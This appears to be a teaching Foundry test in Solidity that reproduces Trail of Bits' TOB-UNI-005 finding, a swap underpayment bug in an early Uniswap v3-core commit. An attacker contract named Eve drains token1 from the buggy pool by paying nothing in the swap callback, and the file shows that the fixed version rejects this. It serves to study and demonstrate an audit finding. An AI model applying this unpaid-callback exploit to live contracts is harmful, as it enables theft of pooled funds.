// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {console2 as console} from "forge-std/console2.sol";
import {Test} from "forge-std/Test.sol";
import {TokenThu} from "sach-thuvien/TokenThu.sol";

interface INhaMay {
    function createPool(address a, address b, uint24 fee) external returns (address);
}

// Giao diện tối thiểu, dùng được cho cả pool trước khi sửa (swap không trả về giá trị) và pool v1.0.0.
interface IPool {
    function initialize(uint160 sqrtPriceX96) external;
    function mint(address recipient, int24 tickLower, int24 tickUpper, uint128 amount, bytes calldata data)
        external
        returns (uint256 amount0, uint256 amount1);
    function token0() external view returns (address);
    function token1() external view returns (address);
}

// Người gọi swap với ba cách trả trong lời gọi ngược: không trả, trả đúng, trả thừa một đơn vị.
contract NguoiGoi {
    uint8 public cheDo; // 0: không trả; 1: trả đúng; 2: trả thừa 1

    function doi(address pool, bool zeroForOne, int256 luong, uint8 _cheDo) external {
        cheDo = _cheDo;
        uint160 gioiHan = zeroForOne ? 4295128740 : 1461446703485210103287273052203988822378723970341;
        (bool ok, bytes memory kq) =
            pool.call(abi.encodeWithSignature("swap(address,bool,int256,uint160,bytes)", address(this), zeroForOne, luong, gioiHan, ""));
        if (!ok) {
            assembly {
                revert(add(kq, 0x20), mload(kq))
            }
        }
    }

    function uniswapV3SwapCallback(int256 d0, int256 d1, bytes calldata) external {
        if (cheDo == 0) return;
        uint256 them = cheDo == 2 ? 1 : 0;
        if (d0 > 0) TokenThu(IPool(msg.sender).token0()).transfer(msg.sender, uint256(d0) + them);
        if (d1 > 0) TokenThu(IPool(msg.sender).token1()).transfer(msg.sender, uint256(d1) + them);
    }
}

// Tái hiện phát hiện TOB-UNI-005 của Trail of Bits (báo cáo kiểm toán v3-core, 2021) trên chuỗi cục bộ.
// Pool "cũ": v3-core commit e401f66a, một bản có lỗi, 8 commit trước commit sửa a4fb75c ("fix swap underpayment bug"). Pool "mới": thẻ v1.0.0 (bản dựng của dự án chính).
// Chạy từ thư mục code/ch12/cu: forge test --match-path 'test/TOB005.t.sol' -vv
contract TOB005Test is Test {
    uint256 constant E18 = 1e18;
    uint160 constant Q96 = 2 ** 96;
    TokenThu t0;
    TokenThu t1;
    NguoiGoi eve;

    function setUp() public {
        TokenThu x = new TokenThu("A", "A");
        TokenThu y = new TokenThu("B", "B");
        (t0, t1) = address(x) < address(y) ? (x, y) : (y, x);
        t0.duc(address(this), 1_000_000 * E18);
        t1.duc(address(this), 1_000_000 * E18);
        eve = new NguoiGoi();
        vm.label(address(eve), "Eve");
    }

    function uniswapV3MintCallback(uint256 a0, uint256 a1, bytes calldata) external {
        t0.transfer(msg.sender, a0);
        t1.transfer(msg.sender, a1);
    }

    function _pool(address nhaMay) internal returns (address pool) {
        pool = INhaMay(nhaMay).createPool(address(t0), address(t1), 3000);
        IPool(pool).initialize(Q96);
        IPool(pool).mint(address(this), -6000, 6000, uint128(1000 * E18), "");
    }

    function _in(string memory nhan, address pool) internal view {
        console.log(string.concat(nhan, " pool_token0 ", vm.toString(t0.balanceOf(pool)), " pool_token1 ", vm.toString(t1.balanceOf(pool))));
        console.log(string.concat(nhan, " eve_token0 ", vm.toString(t0.balanceOf(address(eve))), " eve_token1 ", vm.toString(t1.balanceOf(address(eve)))));
    }

    function test_TruocKhiSua() public {
        address pool = _pool(deployCode("UniswapV3Factory.sol:UniswapV3Factory"));
        console.log("TRUOC_KHI_SUA");
        _in("ban_dau", pool);
        // Eve "bán" một lượng token0 rất lớn và không trả gì trong lời gọi ngược
        uint256 raTruoc = t1.balanceOf(address(eve));
        eve.doi(pool, true, int256(1_000_000 * E18), 0);
        _in("sau_khi_rut", pool);
        console.log("eve_rut_token1_khong_tra_gi", t1.balanceOf(address(eve)) - raTruoc);
    }

    function test_TruocKhiSua_NguoiTraDung() public {
        address pool = _pool(deployCode("UniswapV3Factory.sol:UniswapV3Factory"));
        t0.duc(address(eve), 100 * E18);
        console.log("NGUOI_TRA_DUNG");
        // người trả đúng lượng vẫn qua phép kiểm: mọi phép thử "bình thường" đều qua
        eve.doi(pool, true, int256(10 * E18), 1);
        console.log("tra_dung_10_nhan_token1", t1.balanceOf(address(eve)));
        // người trả thừa một đơn vị bị từ chối
        vm.expectRevert(bytes("IIA"));
        eve.doi(pool, true, int256(10 * E18), 2);
        console.log("tra_thua_1_don_vi IIA");
    }

    function test_SauKhiSua() public {
        address pool = _pool(deployCode("../../out/UniswapV3Factory.sol/UniswapV3Factory.json"));
        console.log("SAU_KHI_SUA");
        vm.expectRevert(bytes("IIA"));
        eve.doi(pool, true, int256(1_000_000 * E18), 0);
        console.log("khong_tra IIA");
        _in("sau_lenh_bi_tu_choi", pool);
        t0.duc(address(eve), 100 * E18);
        eve.doi(pool, true, int256(10 * E18), 2);
        console.log("tra_thua_1_don_vi_nhan_token1", t1.balanceOf(address(eve)));
    }

    // Trên bản đã sửa, người trả đúng vẫn đổi được như trước.
    function test_SauKhiSua_NguoiTraDung() public {
        address pool = _pool(deployCode("../../out/UniswapV3Factory.sol/UniswapV3Factory.json"));
        t0.duc(address(eve), 100 * E18);
        eve.doi(pool, true, int256(10 * E18), 1);
        console.log("SAU_KHI_SUA_NGUOI_TRA_DUNG");
        console.log("tra_dung_10_nhan_token1_ban_sua", t1.balanceOf(address(eve)));
    }
}
